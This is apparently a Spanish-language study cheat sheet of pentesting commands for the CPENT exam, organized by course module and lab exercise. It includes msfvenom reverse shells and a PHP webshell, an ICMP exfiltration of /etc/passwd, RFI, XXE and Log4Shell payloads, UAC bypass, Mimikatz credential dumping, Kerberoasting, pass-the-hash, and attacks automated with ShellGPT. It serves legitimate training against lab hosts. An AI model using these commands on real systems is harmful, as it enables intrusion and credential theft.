# CPENT – Resumen de comandos para el examen

Dec 7, 2026 · @Cesar

Resumen práctico de comandos y herramientas por módulo, basado en tus laboratorios del curso CPENT, ordenado según el flujo de un pentest (reconocimiento → explotación → post-explotación → reporte). Úsalo como hoja de referencia durante la práctica del examen.

## Cómo usar esta guía y flujo del examen

El examen CPENT es 100% práctico (24h o 2×12h). No memorices comandos sueltos: domina el **flujo** y ten a mano la sintaxis. El orden que siguen tus laboratorios es el mismo que conviene en el examen:

1. **Reconocimiento / OSINT** — mapear la superficie de ataque (Módulo 1).
2. **Escaneo y enumeración** — hosts, puertos, servicios, versiones (nmap, db\_nmap).
3. **Explotación** — web, API, SMB, servicios, ingeniería social (Módulos 2–6).
4. **Escalada de privilegios** — Windows/Linux (Módulos 6, 8).
5. **Active Directory** — enumeración, Kerberoasting, PtH/PtT, tickets (Módulo 7).
6. **Movimiento lateral y pivoting** — rutas, túneles, chisel (Módulo 10).
7. **Especializados** — binary exploitation/fuzzing (Módulo 9), IoT (Módulo 11).
8. **Reporte** — documentar hallazgos y limpieza (Módulo 12).

**Credenciales recurrentes de los labs:** usuario `pentester` / contraseña `toor` (Parrot), y `Pa$$w0rd` en máquinas Windows del dominio `LPT.com` / `lpt.com`.

**Consejos de examen:** guarda toda salida (`-oA`, `-oN`, `-oX`), toma capturas de cada hallazgo y flag, y trabaja siempre desde Parrot Security como máquina de ataque (IP típica `192.168.0.18`).

## Metasploit Framework (transversal)

Metasploit aparece en casi todos los módulos: escaneo con base de datos, generación de payloads, handlers y post-explotación.

| Comando | Descripción |
| --- | --- |
| `sudo msfconsole` | Inicia la consola de Metasploit |
| `msfconsole -q -x "use multi/handler; set payload windows/x64/meterpreter/reverse_tcp; set lhost <IP>; set lport <PUERTO>; exploit"` | Arranca un handler en una sola línea |
| `db_status` / `workspace -a LPT` | Verifica BD PostgreSQL / crea workspace |
| `db_nmap -sP 192.168.0.0/24` | Ping sweep guardado en la BD |
| `db_nmap -sS -sV -A 192.168.0.2-70` | Escaneo SYN + versiones + agresivo en la BD |
| `db_nmap -v -sV 192.168.177.0/24` | Escaneo de versiones de toda la subred |
| `db_import nmapscan.xml` | Importa resultados de un XML de nmap |
| `hosts` / `services` / `hosts -c address,os_name` | Consulta tablas de la BD |
| `search ms17-010` / `search eternalblue` | Busca módulos/exploits |
| `use exploit/windows/smb/ms17_010_eternalblue` | Selecciona un exploit |
| `set RHOSTS` / `set LHOST` / `set PAYLOAD` / `show options` | Configura el módulo |
| `exploit` / `run` | Lanza el exploit |
| `sessions -l` / `sessions -i 1` | Lista / entra a una sesión |

**Generación de payloads con msfvenom:**

| Comando | Descripción |
| --- | --- |
| `msfvenom --list payloads` / `--list encoders` / `--help platforms` | Lista payloads, encoders y plataformas |
| `msfvenom -a x86 --platform windows -p windows/meterpreter/reverse_tcp LHOST=<IP> LPORT=8080 -e x86/shikata_ga_nai -f exe -o shell.exe` | EXE Windows cifrado con shikata\_ga\_nai |
| `msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=<IP> LPORT=4444 -f exe -o payload.exe` | Payload meterpreter 64-bit |
| `msfvenom -p windows/meterpreter/reverse_tcp -e x86/shikata_ga_nai -i 5 -b '\x00' lhost=<IP> lport=443 -f exe > shikata.exe` | 5 iteraciones, evita byte nulo |
| `msfvenom -p php/reverse_php lport=4444 lhost=<IP> > shell.php` | Webshell PHP |
| `python3 -m http.server 8000` | Servidor para entregar el payload a la víctima |

**Pattern / offset (para BOF):** `./pattern_create.rb -l 400 [-s ABC]` genera el patrón; dentro de gdb se usan `pattern_create` y `pattern_offset <valor_EIP/RIP>`.

**Anti-forense en Meterpreter:** `timestomp` (altera marcas MACE), `clearev`, `getsystem` (escala a SYSTEM).

### Labs del módulo (comandos por ejercicio)

- **Ex.1 – Explorando el framework:** `sudo msfconsole`, `tips`, `db_nmap -v -sV 192.168.177.0/24`; importar: `nmap -sC 192.168.177.0/24 -oX nmapscan.xml` → `db_import nmapscan.xml` (`db_import -h` para opciones).
- **Ex.2 – Utilidades:** `./pattern_create.rb -l 400 [-s ABC]`; `msfvenom --list payloads/encoders`, `msfvenom --help platforms`; generar: `msfvenom -a x86 --platform windows -p windows/meterpreter/reverse_tcp LHOST=192.168.177.18 LPORT=8080 -e x86/shikata_ga_nai -f exe -o ~/Desktop/apache-update.exe`; compartir con `python3 -m http.server`; PowerShell payload vía `setoolkit` (opciones 1 → 9 → 2), servir `power.ps1` y ejecutarlo en la víctima.
- **Ex.3 – Trabajando con el framework:** `db_nmap -sP 192.168.177.0/24`, `db_nmap -sS 192.168.177.100`, `services`; `search ms17-010`; en Meterpreter: protocolo TLV (multicanal), `timestomp` (anti-forense, MACE), `get_timeouts`.

## Módulo 1 — OSINT y mapeo de superficie de ataque

**OSINT de personas y dominios:**

| Comando | Descripción |
| --- | --- |
| `sherlock "Elon Musk"` | Busca un usuario en cientos de redes sociales |
| `maigret "Elon Musk" --html` | Perfila un usuario en 3000+ sitios y genera reporte HTML |
| `site:` `inurl:` `allintitle:` `filetype:` | Google Dorks (ver GHDB en exploit-db.com/google-hacking-database) |

También: `theHarvester`, Recon-ng, SpiderFoot, buckets.grayhatwarfare.com (cloud), cylect.io.

**Descubrimiento de hosts y escaneo:**

| Comando | Descripción |
| --- | --- |
| `netdiscover -i eth0 -p` | Descubrimiento pasivo por ARP |
| `sudo netdiscover -i eth0 -r 192.168.0.0/24` | Descubrimiento activo de un rango |
| `nmap -sn 192.168.0.0/24` | Ping sweep (hosts vivos) |
| `nmap -sT 192.168.0.0/24` | TCP connect scan |
| `nmap -O 192.168.0.X` | Fingerprinting de SO |
| `dmitry -pf <IP>` / `dmitry -pb <IP>` | Escaneo de puertos / banner grabbing |

**hping3 (escaneo y scripting TCL):**

| Comando | Descripción |
| --- | --- |
| `sudo hping3 --scan known <IP> -S` | Escanea puertos conocidos (/etc/services) con flag SYN |
| `sudo hping3 --scan '0-3000' <IP> -S` | Escanea un rango de puertos |
| `sudo hping3 -2 -p 500 <IP> -d 139 -E attack.sig` | Envía datos UDP a un puerto |
| `sudo hping3 <IP> --listen signature --safe --icmp` | Escucha/recibe archivos por ICMP |
| `sudo hping3 <IP> --icmp -d 100 --sign signature --file /etc/passwd` | Exfiltra un archivo por ICMP |

**Captura y guardado:** `sudo tcpdump -i eth1 -nX`, `sudo wireshark`; convertir XML de nmap a HTML con `xsltproc -o scanresults.html /usr/share/nmap/nmap.xsl scan.xml`.

**Bash scripting:** automatiza nmap + hydra (p. ej. `nmap -sP $ip_range -oG out.txt`, `nmap -p 21 $(cat open.txt) -oG final.txt`).

### Labs del módulo (comandos por ejercicio)

- **OSINT en la web (dorks):** `site:certifiedhacker.com -site:www.certifiedhacker.com`, `site:certifiedhacker.com inurl:Support`, `site:certifiedhacker.com allintitle:login`; GHDB en exploit-db.com/google-hacking-database; cloud en buckets.grayhatwarfare.com.
- **OSINT de empleados:** `sherlock "Elon Musk"`, `maigret "Elon Musk" --html` (reporte en `/home/pentester/reports/`), cylect.io (WebMii/Spokeo).
- **Descubrir dispositivos (Netdiscover + Nmap):** `netdiscover -h`, `sudo netdiscover -i eth0 -p`, `sudo netdiscover -i eth0 -r 192.168.0.0/24`, `nmap -sn 192.168.0.0/24`, `nmap -sT 192.168.0.0/24`.
- **DMitry:** `dmitry -pf <IP>` (puertos), `dmitry -pb <IP>` (banner).
- **hping3:** `sudo hping3 --scan known <IP> -S`, `sudo hping3 --scan '0-3000' <IP> -S`; envío por ICMP: `sudo hping3 <IP> --listen signature --safe --icmp` y `sudo hping3 <IP> --icmp -d 100 --sign signature --file /etc/passwd`. Scripting TCL: `hping send {ip(daddr=<IP>)+icmp(type=8,code=0)}`.
- **Bash scripting:** `bash pentest.sh` (recon FTP + diccionario con Hydra); dentro: `nmap -sP $ip_range -oG out.txt`, `nmap -p 21 $(cat open.txt) -oG final.txt`.
- **Workspaces y db\_nmap:** `sudo msfconsole`, `workspace -a LPT`, `db_nmap -sP/-sS/-sV/-A 192.168.0.2-70`, `hosts -c address,os_name`.
- **Construir BD de scanning:** exportar XML con nmap y `xsltproc -o scanresults.html /usr/share/nmap/nmap.xsl scan.xml`.
- **OS Fingerprinting:** `sudo nmap -O 192.168.0.X` (ruidoso; evita si necesitas sigilo).
- **Automatización con IA:** generar script Python de mapeo de superficie y correrlo con `python3 Attack_Surface_Mapping.py`.

## Módulo 2 — Ingeniería social

| Comando | Descripción |
| --- | --- |
| `sudo su` (contraseña `toor`) | Eleva a root antes de las herramientas |
| `setoolkit` | Lanza el Social-Engineer Toolkit (SET) |
| `pluma dark-phish.py` | Edita el script (cambiar `127.0.0.1` por la IP atacante, línea 30) |
| `python3 dark-phish.py` | Lanza la campaña de phishing |

En SET, los vectores típicos del examen: **Website Attack Vectors** (clonado de sitios / credential harvester) y **PowerShell Attack Vectors** (opción 9). El payload PowerShell generado queda en `/root/.set/reports/powershell/`.

### Labs del módulo (comandos por ejercicio)

- **SET – Site Cloner (Credential Harvester):** `sudo su` → `setoolkit` → `1` (Social-Engineering Attacks) → `2` (Website Attack Vectors) → `3` (Credential Harvester) → `2` (Site Cloner) → IP del POST back (`192.168.0.18`) → URL a clonar (p. ej. `http://www.moviescope.com`). Las credenciales capturadas quedan en la terminal.
- **SET – QRCode Generator:** `setoolkit` → `1` → `8` (QRCode Generator Attack Vector) → URL destino (`http://192.168.0.18`). El QR se guarda en `/root/.set/reports/qrcode_attack.png`; se combina con el Site Cloner.
- **Dark-Phish:** `pluma dark-phish.py` (editar línea 30: cambiar `127.0.0.1` por la IP atacante) → `python3 dark-phish.py`.

## Módulo 3 — Web Application Penetration Testing

**Footprinting y fingerprinting web:**

| Comando | Descripción |
| --- | --- |
| `whatweb www.luxurytreats.com` | Identifica tecnologías/CMS del sitio |
| `whatweb -v www.luxurytreats.com` | Salida detallada (verbose) |
| `whatweb --log-verbose=report www.luxurytreats.com` | Exporta el resultado a archivo |

**Enumeración WordPress y exploits:**

| Comando | Descripción |
| --- | --- |
| `wpscan --url http://www.cpent.com --enumerate p` | Enumera plugins de WordPress |
| `wpscan --url <URL> --enumerate u` | Enumera usuarios |
| `searchsploit ebook download 1.1` | Busca exploits públicos del plugin |
| `searchsploit -m 39575` | Copia el exploit (id 39575) al directorio actual |
| `dirbuster` | Fuerza bruta de directorios/archivos (hallar la webshell) |

**SQL Injection con sqlmap:**

| Comando | Descripción |
| --- | --- |
| `sqlmap -u "<URL>" --dbs` | Enumera bases de datos |
| `sqlmap -u "<URL>" --method POST --data "<POST>" -p '<param>' -D hotel --tables` | Lista tablas de la BD hotel |
| `sqlmap -u "<URL>" --method POST --data "<POST>" -p '<param>' -D hotel -T CustomerLogin --dump` | Vuelca una tabla |

**Webshell y shells inversas:**

| Comando | Descripción |
| --- | --- |
| `msfvenom -p php/reverse_php lport=4444 lhost=<IP> > shell.php` | Crea webshell PHP |
| `python3 -m http.server 8000` | Comparte el payload |
| `nc -lvp 4444` | Listener de Netcat |
| `net user` / `net user Administrator` (vía command injection) | Enumera cuentas desde la web |

**Log4j (Log4Shell):** `docker run --network host log4j-shell-poc`, listener `nc -lvp 9001`, y `python3 poc.py --userip <IP> --webport 8000 --lport 9001`.

También útiles: Nikto, Gobuster, WhatWeb, Burp Suite (intercept/repeater), IDOR (cambiar `id=1` a `id=2` en la URL).

### Labs del módulo (comandos/payloads por ejercicio)

- **Ex.1 – WhatWeb:** `whatweb <sitio>`, `whatweb -v <sitio>`, `whatweb --log-verbose=report <sitio>`.
- **Ex.2/3 – Footprinting y vuln scan con IA:** generar y correr `python3 Website_Footprinting.py` y `python3 Web_Vulnerability_Scanning.py` (usan Nikto, Gobuster, fuzzing).
- **Ex.4 – Directory Traversal (WordPress):** `wpscan --url http://www.cpent.com --enumerate p` → `searchsploit ebook download 1.1` → `searchsploit -m 39575`. Payload en el navegador: `http://www.cpent.com/wp-content/plugins/ebook-download/filedownload.php?ebookdownloadurl=../../../wp-config.php`.
- **Ex.5 – BOLA (Juice Shop):** `sudo docker run -d -p 80:3000 bkimminich/juice-shop`; con Burp, modificar el ID en `GET /rest/basket/<id>` para leer cestas ajenas; scoreboard en `/#/score-board`.
- **Ex.6 – Dictionary attack (Burp Intruder):** tipo **Cluster bomb**, posiciones en usuario y password, wordlists en `/home/pentester/Wordlists`; ordenar por **Length** para hallar la combinación válida (`mike`/`prince`).
- **Ex.7 – Subir shell PHP:** login WordPress (`mike/prince`), editar el tema `404.php` e insertar un command shell PHP.
- **Ex.8 – DirBuster + shell:** `dirbuster` (Pure Brute Force, charset `a-z0-9`), localizar `http://www.cpent.com/wp-content/themes/twentyfifteen/404.php` y ejecutar: `...404.php?cmd=whoami`.
- **Ex.9 – ZAP:** `zaproxy`; detecta XSS persistente y SQLi (High) en `ContactUs.aspx`.
- **Ex.10 – SQLi con sqlmap:** `sqlmap -u "www.luxurytreats.com" --method POST --data "<POST>" -p 'ctl00$BodyContentPlaceholder$txt_email' --dbs` → `-D hotel --tables` → `-D hotel -T CustomerLogin --dump`.
- **Ex.11 – Schema + credenciales (Juice Shop):** payload URL-encoded `UNION%20SELECT%20*%20FROM%20sqlite_master--`.
- **Ex.12 – SQLi con IA (ShellGPT):** `bash sgpt.sh` y `sgpt --shell "...SQL injection on http://testphp.vulnweb.com/listproducts.php?cat=1..."`.
- **Ex.13 – Stored XSS y manipulación de parámetros:** en moviescope.com, editar la cookie `mscope` y manipular el `ID` del perfil.
- **Ex.14 – LFI (bWAPP):** `service apache2 stop && docker run -d -p 80:80 raesene/bwapp`; payload: `http://192.168.0.19/rlfi.php?language=/etc/passwd&action=go`.
- **Ex.15 – CSRF (bWAPP):** bug *CSRF (Transfer Amount)*; ver el HTML del formulario y forzar la transferencia.
- **Ex.16 – IDOR (bWAPP):** bug *Insecure DOR (Order Tickets)*; interceptar con Burp y modificar el identificador del pedido.
- **Ex.17 – RFI (DVWA):** `msfvenom -p php/reverse_php lport=4444 lhost=192.168.0.18 > shell.php`, `python3 -m http.server 8000`, `nc -lvp 4444`; payload: `http://192.168.0.20:8080/dvwa/vulnerabilities/fi/?page=http://192.168.0.18:8000/shell.php`.
- **Ex.18 – OS Command Injection (DVWA):** encadenar con separadores (`;`, `&&`, `|`): `| hostname`, `| whoami`, `| net user Administrator`, `| net accounts`, `| tasklist`.
- **Ex.19 – Log4Shell:** `docker run --network host log4j-shell-poc`, `nc -lvp 9001`, `python3 poc.py --userip 192.168.0.18 --webport 8000 --lport 9001`.
- **Ex.20/21 – Deployment/config y cripto débil con IA:** prompts de IA para detectar malas configuraciones de despliegue y cifrado débil.

## Módulo 4 — API y JSON Web Token (JWT)

| Comando | Descripción |
| --- | --- |
| `sudo nano /etc/hosts` | Añade la entrada del host objetivo |
| `nmap -sS <IP>` / `nmap -sV <IP>` | Descubre puertos y servicios de la API |
| `curl -o docker-compose.yml <URL>` | Descarga el despliegue de crAPI (OWASP) |
| `cd jwt_tool/` | Entra al directorio de jwt\_tool |
| `python3 jwt_tool.py <token>` | Decodifica cabecera y payload del JWT |
| `python3 jwt_tool.py <token> -C -d /usr/share/seclists/Passwords/Common-Credentials/10k-most-common.txt` | Fuerza bruta de la clave secreta de firma |

**Ataques a JWT (manuales con jwt.io):**

- **Algoritmo `none`:** cambiar el header de `RS256` a `none` para forjar un token sin firma de un usuario inexistente.
- **Base64URL encode:** usar base64.guru para re-codificar header/payload modificados.
- **Escalada:** modificar el payload (p. ej. añadir `["user:admin"]`) y reemplazar el Bearer token en la cabecera `Authorization` vía Burp Repeater.

Flujo típico: interceptar con Burp → copiar token → analizar/forjar con jwt\_tool o jwt.io → reenviar la petición modificada.

### Lab — Information Gathering en DVWS (SOAP / XXE)

Reconocimiento del servicio SOAP de DVWS en la Ubuntu (`192.168.0.19`) y confirmación de una vulnerabilidad XXE.

**Comandos de reconocimiento:**

- `docker-compose up` dentro de `dvws-node` (levanta DVWS en `http://192.168.0.19:8080/`)
- `nmap -sS 192.168.0.19` — puertos abiertos (SYN scan)
- `nmap -sV 192.168.0.19` — servicios/versiones (identifica el del puerto 9090)
- WSDL del servicio SOAP: `http://192.168.0.19:8080/dvwsuserservice?wsdl`

**Petición SOAP a la operación Username (Burp Repeater):**

```http
POST /dvwsuserservice/ HTTP/1.1
User-Agent: Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/85.0.4164.0 Safari/537.36 autochrome/red
Connection: close
SOAPAction: Username
Content-Type: text/xml;charset=UTF-8
Host: dvws.local
Content-Length: 463

<soapenv:Envelope xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance" xmlns:xsd="http://www.w3.org/2001/XMLSchema" xmlns:soapenv="http://schemas.xmlsoap.org/soap/envelope/" xmlns:urn="urn:examples:usernameservice">
<soapenv:Header/>
<soapenv:Body>
 <urn:Username soapenv:encodingStyle="http://schemas.xmlsoap.org/soap/encoding/">
 <username xsi:type="xsd:string">gero et</username>
</urn:Username>
</soapenv:Body>
</soapenv:Envelope>
```

**Payload XXE (lee /etc/passwd vía entidad externa):**

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE root [
  <!ENTITY exploit SYSTEM "file:///etc/passwd">
]>
<soapenv:Envelope xmlns:soapenv="http://schemas.xmlsoap.org/soap/envelope/"
                  xmlns:urn="urn:UserService">
  <soapenv:Header/>
  <soapenv:Body>
    <urn:Username>
      <username>&exploit;</username>
    </urn:Username>
  </soapenv:Body>
</soapenv:Envelope>
```

Se envía desde Burp Repeater; si la respuesta refleja el contenido de `/etc/passwd`, la XXE queda confirmada.

### Más labs del módulo (comandos/payloads por ejercicio)

- **Ex.2 – API recon con IA (ShellGPT):** `bash sgpt.sh` y `sgpt --shell "...API reconnaissance on https://petstore.swagger.io/ ..."`.
- **Ex.3 – Escaneo de vulns en APIs (crAPI + ZAP):** `curl -o docker-compose.yml https://raw.githubusercontent.com/OWASP/crAPI/main/deploy/docker/docker-compose.yml`, `docker-compose -f docker-compose.yml --compatibility up -d`; en ZAP: Active Scan sobre `http://192.168.0.19:8888`.
- **Ex.4 – NoSQL Injection (DoS):** en Juice Shop, inyectar sleep en la ruta de reviews: `http://192.168.0.19/rest/products/sleep(2000)/reviews` (200 ms = `sleep(200)`).
- **Ex.5 – JWT inseguro (alg none):** decodificar el token en jwt.io, cambiar `RS256` a `none`, modificar el email a `jwtn3d@juice-sh.op`, re-codificar en base64.guru y reenviar por Burp Repeater.
- **Ex.6 – BOLA (crAPI):** Mailhog en `http://192.168.0.19:8025` (PIN/VIN); interceptar `GET /identity/api/v2/vehicle/vehicles` y manipular IDs de vehículo de otros usuarios.
- **Ex.7 – BFLA (crAPI):** sobre una petición `PUT` en Repeater, cambiar el método a `OPTIONS` para listar métodos permitidos, luego a `DELETE` para abusar de la función.
- **Ex.8 – API oculta (DVWS):** Swagger en `http://192.168.0.19:8080/api-docs/`; probar `/api/v1/info` con *Try it out* y enviar el GET a Repeater.
- **Ex.9 – XPath Injection (DVWS):** sobre `GET /api/v2/release/0.0.1`, payload `0.0.1' or 1=1 or 'a'='a` (hex-encoded) en Burp Repeater.
- **Ex.10 – Brute-force de clave JWT (jwt\_tool):** `cd jwt_tool/`, `python3 jwt_tool.py <token>`, `python3 jwt_tool.py <token> -C -d /usr/share/seclists/Passwords/Common-Credentials/10k-most-common.txt`; luego en jwt.io añadir `["user:admin"]` al payload, re-firmar con la clave hallada y reenviar el Bearer modificado.

## Módulo 5 — Evasión de defensas perimetrales

**Evasión de firewall / IDS con nmap:**

| Comando | Descripción |
| --- | --- |
| `nmap -sS -O certifiedhacker.com` | SYN stealth scan + SO |
| `nmap -f certifiedhacker.com` | Fragmenta paquetes para evadir |
| `nmap -mtu 24 certifiedhacker.com` | Fragmenta con MTU específico |
| `nmap --source-port 53 certifiedhacker.com` | Spoofea el puerto de origen (DNS) |
| `nmap -sT -Pn --spoof-mac Dell certifiedhacker.com` | Spoofea la MAC de un fabricante |
| `nmap -sC 192.168.0.51 -n` | Scripts por defecto sin resolución DNS |
| `nmap --script http-waf-detect certifiedhacker.com` | Detecta WAF |

También: `whatwaf -u <URL>` para identificar el WAF.

**iptables (simular/comprender el filtrado):**

| Comando | Descripción |
| --- | --- |
| `sudo iptables -P INPUT DROP` | Bloquea todo el tráfico entrante |
| `sudo iptables -L` | Lista las reglas |
| `sudo iptables -F` | Limpia las reglas |
| `sudo iptables -A INPUT -j REJECT --reject-with icmp-host-prohibited` | Emula respuesta de un ACL |
| `sudo iptables -P INPUT ACCEPT` | Restablece la política por defecto |

**Proxychains:**

| Comando | Descripción |
| --- | --- |
| `pluma /etc/proxychains.conf` | Configura la cadena de proxies |
| En msfconsole: `search socks` | Módulo de servidor SOCKS proxy |
| `sudo proxychains nmap -sS <IP>` | Escanea a través de proxychains |

**Evasión de Windows Defender:** generar código PowerShell con `setoolkit` (vector 9), entregarlo a la víctima y recibir una sesión meterpreter en Parrot.

### Labs del módulo (comandos por ejercicio)

- **Ex.1 – Nmap contra defensas:** `nmap -sC 192.168.0.51 -n`; capturar con Wireshark (filtro `ip.dst == 192.168.0.51`).
- **Ex.2 – Identificar/bypass de firewall (iptables):** `sudo iptables -P INPUT DROP`, `sudo iptables -L`, `sudo iptables -A INPUT -j REJECT --reject-with icmp-host-prohibited`, `sudo iptables -F`, `sudo iptables -P INPUT ACCEPT`; comparar respuestas con `ping`, `traceroute`, `nmap`, `hping3`.
- **Ex.3 – HTTP Tunneling con HTTPort/HTTHost:** HTTHost escucha en `0.0.0.0:80` (password `magic`); HTTPort mapea Local port 21 → Remote host `172.19.19.17:21` vía `172.19.19.9:80`. El firewall bloquea `ftp 172.19.19.17`, pero `ftp 127.0.0.1` pasa por el túnel.
- **Ex.4 – Evasión con SET (PowerShell):** `sudo setoolkit` → `1` → `9` (PowerShell Attack Vectors) → `1` → IP Parrot (`192.168.0.18`) → puerto `443`. Payload en `/root/.set/reports/powershell/`; ejecutar en la víctima para abrir meterpreter.
- **Ex.5 – Proxychains:** `pluma /etc/proxychains.conf`, en msfconsole `search socks`, `sudo proxychains nmap -sS <IP>`.
- **Ex.6 – WAF fingerprinting:** `nmap --script http-waf-detect certifiedhacker.com` y `whatwaf -u <URL>`.
- **Ex.7 – Enumerar ACL y bypass de WAF con Nmap:** `nmap -sS -O certifiedhacker.com`, `-p 80`, `nmap -f ...` (fragmentar), `nmap -mtu 24 ...`, `nmap --source-port 53 ...`, `nmap -sT -Pn --spoof-mac Dell ...`.

## Módulo 6 — Windows Exploitation y escalada de privilegios

**Enumeración SMB y EternalBlue:**

| Comando | Descripción |
| --- | --- |
| `nmap --script smb-os-discovery <IP>` | Descubre SO vía SMB |
| `nmap -sC <IP>` | Scripts por defecto |
| `use auxiliary/scanner/smb/smb_ms17_010` | Verifica vulnerabilidad MS17-010 |
| `use exploit/windows/smb/ms17_010_eternalblue` | Exploit EternalBlue |

**Payload + handler (client-side):**

| Comando | Descripción |
| --- | --- |
| `msfvenom -p windows/meterpreter/reverse_tcp -e x86/shikata_ga_nai -i 5 -b '\x00' lhost=<IP> lport=443 -f exe > shikata.exe` | Genera payload evadido |
| `use exploit/multi/handler` + `set payload windows/meterpreter/reverse_tcp` + `exploit` | Handler a la escucha |
| `searchsploit videocharge studio` | Busca exploit de app vulnerable |

**Post-explotación / escalada en meterpreter:**

| Comando | Descripción |
| --- | --- |
| `sysinfo` / `getuid` | Información del sistema y usuario |
| `getsystem` | Escala a NT AUTHORITY\\SYSTEM |
| `hashdump` | Vuelca hashes SAM |
| `run post/windows/manage/enable_rdp` | Habilita RDP en la víctima |
| `load powershell` + `powershell_shell` | Accede a PowerShell desde meterpreter |

**Crackeo de hashes:** `export CPUID_DISABLE=1` y `sudo john --format=nt hashes.txt` (John the Ripper); o hashcat.

**Cuentas y RDP (desde shell):** `net user test test /add`, `net localgroup "Remote Desktop Users" CPENT /add`, `net localgroup "Administrators" CPENT /add`.

**LOLBins / LOLBAS:** `certutil -decode` (decodifica base64), `bitsadmin`, `Invoke-WebRequest -Uri <URL> -OutFile <ruta>` para descargar.

**PowerShell Empire:** `powershell-empire server` + `powershell-empire client`; `agents` (lista agentes), `usemodule powershell_situational_awareness_host_winenum`, `usemodule powershell_privesc_bypassuac_fodhelper` (bypass UAC), `mimikatz`; GUI = Starkiller en `http://localhost:1337`.

### Labs del módulo (comandos por ejercicio)

- **Ex.1 – Enumerar SMB:** `nmap --script smb-os-discovery <IP>`, `nmap -sC <IP>`; buscar en searchsploit/exploit-db.
- **Ex.2 – Explotar SMB (EternalBlue):** `use auxiliary/scanner/smb/smb_ms17_010`, `search eternalblue`, `use exploit/windows/smb/ms17_010_eternalblue`, set RHOST/LHOST + `windows/x64/meterpreter/reverse_tcp`, `exploit`.
- **Ex.3 – Privilege escalation:** payload `msfvenom ... -e x86/shikata_ga_nai -i 5 -b '\x00' ...`; `getsystem`, `hashdump`; crackear con `export CPUID_DISABLE=1` + `sudo john --format=nt hashes.txt`; RDP: `run post/windows/manage/enable_rdp` + `net localgroup "Remote Desktop Users" CPENT /add`.
- **Ex.4 – LOLBins/LOLBAS:** `certutil -decode`, `bitsadmin`, `Invoke-WebRequest -Uri <URL> -OutFile <ruta>`.
- **Ex.5 – PowerShell Empire:** `powershell-empire server` + `... client`; `agents`, `usemodule powershell_situational_awareness_host_winenum`, `usemodule powershell_privesc_bypassuac_fodhelper`, `mimikatz`; GUI Starkiller en `http://localhost:1337`.
- **Ex.6 – Buffer Overflow (VideoCharge Studio):** `searchsploit videocharge studio`; generar `.vsc` malicioso, compartir con `python3 -m http.server 8000`, `use exploit/multi/handler` + `reverse_tcp`; la víctima ejecuta el archivo y abre meterpreter.
- **Ex.7 – Bypass UAC con UACMe:** `msfvenom ... -o payload.exe` y `payload1.exe` (puertos 8888 y 7777), `python -m http.server 8080`; subir `Akagi64.exe` y correr `./Akagi64.exe 23 "C:\Users\Admin\Downloads\payload1.exe"`; verificar con `whoami /groups` (High Mandatory Level).
- **Ex.8 – Abuso de High Integrity Level:** comprobar UAC con `Get-ItemProperty 'HKLM:\...\Policies\System' | Select-Object EnableLUA` y `ConsentPromptBehaviorAdmin`; abusar del nivel alto de integridad para escalar.
- **Ex.9 – Auto Elevate (bypass UAC):** usar binarios auto-elevables (fodhelper/eventvwr/sdclt) para ejecutar código sin prompt.
- **Ex.10 – Evasión de Defender:** generar un reverse shell PowerShell personalizado y ejecutarlo evitando la detección en tiempo real; `nc -lvp 4444` como listener.

## Módulo 7 — Active Directory Penetration Testing

**Enumeración básica del dominio:**

| Comando | Descripción |
| --- | --- |
| `net user` / `net user /domain` | Usuarios locales / del dominio |
| `net user <usuario> /domain` | Detalle de un usuario del dominio |
| `rpcclient -U <user> <IP>` | Enumeración RPC (usuarios, políticas, shares) |
| `sudo nmap -p 389 -T4 -A 192.168.177.0/24` | Enumera DC vía LDAP |

**Enumeración con PowerView / BloodHound / NetExec:**

| Comando | Descripción |
| --- | --- |
| `Import-Module .\PowerView.ps1` | Carga PowerView |
| `Get-NetUser` | Enumera usuarios (busca pre-auth en useraccountcontrol) |
| `set-executionpolicy Bypass` | Evita la política de ejecución en la sesión |
| SharpHound + BloodHound | Recolección y análisis de rutas de ataque |
| NetExec (nxc) | Brute-force SMB y acceso a shares del DC |

**Kerberoasting:**

- PowerShell: `Invoke-Kerberoast -OutputFormat HashCat | Select-Object -ExpandProperty hash | Out-File -Encoding ASCII kerb-Hash1.txt`
- Rubeus: `Rubeus.exe kerberoast /format:hashcat > Hashfile`
- Impacket: `impacket-GetUserSPNs -request LPT.com/CPENT`
- Crackeo: `hashcat -m 1000 -a 0 ntlm.txt /usr/share/wordlists/rockyou.txt` (`-m 1000` = NTLM, `-a 0` = diccionario)

**Mimikatz — volcado de credenciales:**

| Comando | Descripción |
| --- | --- |
| `privilege::debug` | Habilita SeDebugPrivilege |
| `token::elevate` | Eleva privilegios del token |
| `sekurlsa::logonpasswords` | Vuelca credenciales de LSASS (NTLM/SHA1) |
| `sekurlsa::msv` | Vuelca hashes de usuarios locales/dominio |
| `sekurlsa::tickets` / `sekurlsa::tickets /export` | Lista / exporta tickets Kerberos |
| `lsadump::lsa` | Vuelca secretos de LSA |

**Pass-the-Hash / Pass-the-Ticket / Overpass-the-Hash:**

- PtH: `sekurlsa::pth /user:<usuario> /domain:LPT.com /ntlm:<hash> /run:"<comando>"`
- PtT: `kerberos::ptt <ruta.kirbi>`
- Overpass-the-Hash: `sekurlsa::pth /user:Administrator /domain:LPT.com /sha1:<SHA1> /aes256:<AES256>`
- PsExec: `use exploit/windows/smb/psexec` (Metasploit) o `psexec.exe \\<host> cmd.exe`

**Meterpreter en el dominio:** `background`, `sessions -i 1`, `load extapi` (ADSI), `load kiwi` + `kiwi_cmd kerberos::list`. Golden/Silver Ticket se crean con mimikatz (`kerberos::golden`). El PtH evita crackear el hash: se pasa directamente para autenticar.

### Labs del módulo (comandos por ejercicio)

- **Ex.1 – Explorar el entorno AD (Kerberoasting):** `net user /domain`; `Invoke-Kerberoast -OutputFormat HashCat | Select-Object -ExpandProperty hash | Out-File -Encoding ASCII kerb-Hash1.txt`; `Rubeus.exe kerberoast /format:hashcat > Hashfile`; `impacket-GetUserSPNs -request LPT.com/CPENT`; `Import-Module .\RiskySPNs.psm1`.
- **Ex.2 – AD con Meterpreter:** `background`, `sessions -i 1`, `load extapi`, `use exploit/windows/smb/psexec`, `getsystem`, `shell` + `net user tester P@@12345 /ADD`, `load kiwi` + `kiwi_cmd kerberos::list`.
- **Ex.3 – Enumeración RPC:** `rpcclient -U Hand 192.168.177.19`, `rpcclient -U Administrator 192.168.177.19` (comandos: `enumdomusers`, `queryuser`, `getdompwinfo`).
